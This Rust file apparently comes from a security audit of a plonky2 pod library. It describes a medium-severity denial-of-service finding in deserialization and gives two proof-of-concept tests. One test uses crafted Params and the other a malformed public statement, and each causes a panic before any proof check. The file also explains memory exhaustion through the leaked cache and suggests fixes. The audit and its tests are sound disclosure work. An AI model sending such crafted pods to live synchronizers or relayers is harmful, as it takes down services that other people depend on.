//! # Finding 4 (Medium): DoS from untrusted serialized pods, before any proof check
//!
//! Relevant to scenarios 5, 6, 8 and 10: the synchronizer, archiver and relayer deserialize pods
//! sent by users.
//!
//! ## 4a. Attacker-chosen `Params` drive circuit building
//!
//! `MainPod::deserialize_data` (`src/backends/plonky2/mainpod/mod.rs` ~L906) fetches the
//! recursive MainPod circuit data for the `params` in the serialized pod. For a params value
//! that hasn't been seen before, this builds the full circuit.
//!
//! - **Cost:** minutes of CPU and gigabytes of memory per distinct params value. The result is
//!   leaked permanently into the in-memory cache (`src/cache/mem.rs`, `Box::leak`), so an
//!   attacker can exhaust memory by sending pods with many params variants.
//! - **Panics:** invalid params panic, e.g. the `assert!` on the statement table size in
//!   `MainPodVerifyTarget::new_virtual` (`circuits/mainpod/mod.rs` ~L2120).
//! - **Stuck cache:** after such a panic the cache entry for that key stays `None`, so later calls
//!   with the same params spin forever waiting for it.
//!
//! ## 4b. Malformed public statements panic
//!
//! `MainPod::try_from(SerializedMainPod)` converts the backend public statements to middleware
//! statements with `.expect("valid statement")` (`mainpod/mod.rs` ~L876, same at
//! `mock/mainpod.rs` ~L336). `Predicate::BatchSelf` reaches an `unreachable!()` in
//! `mainpod/statement.rs`. This runs before `verify()` and only needs a parseable proof.
//!
//! ## Suggested fix
//!
//! - Check `params` against an allowlist before any cache access.
//! - Make the cache robust to a panicking builder.
//! - Make statement conversion fallible inside `deserialize_data`, returning an error.

use crate::{
    backends::plonky2::mainpod::{self, Prover},
    frontend::{self, MainPodBuilder, SerializedMainPod},
    middleware::{NativePredicate, Params, Predicate},
};

/// PoC 4a: params with `max_statements = 300` panic inside circuit building, triggered from
/// deserialization alone.
#[test]
#[should_panic]
fn poc_params_panic_on_deserialization() {
    let params = Params {
        max_statements: 300, // statement_table_size > 256 -> assert! in MainPodVerifyTarget::new_virtual
        ..Default::default()
    };
    let json = serde_json::json!({
        "params": params,
        "podType": [1, "Main"],
        "vdSet": {"vds_hashes": []},
        "publicStatements": [],
        "data": {"public_statements": [], "proof": "", "verifier_only": "", "common_hash": ""}
    });
    let ser: SerializedMainPod = serde_json::from_value(json).unwrap();
    let _ = frontend::MainPod::try_from(ser);
}

/// PoC 4b: an `Equal` statement with no arguments in the public statements of an otherwise real
/// serialized MainPod panics in `MainPod::try_from`, before any proof verification.
#[test]
#[should_panic]
fn poc_malformed_statement_panics_on_deserialization() {
    let params = Params::default();
    let vd_set = &*crate::middleware::DEFAULT_VD_SET;
    let mut builder = MainPodBuilder::new(&params, vd_set);
    builder.pub_op(frontend::Operation::ne(1, 2)).unwrap();
    let pod = builder.prove(&Prover {}).unwrap();
    let ser: SerializedMainPod = pod.into();
    let mut json = serde_json::to_value(&ser).unwrap();
    let malformed = mainpod::Statement(Predicate::Native(NativePredicate::Equal), vec![]);
    json["data"]["public_statements"] = serde_json::to_value(vec![malformed]).unwrap();
    let ser2: SerializedMainPod = serde_json::from_value(json).unwrap();
    let _ = frontend::MainPod::try_from(ser2);
}
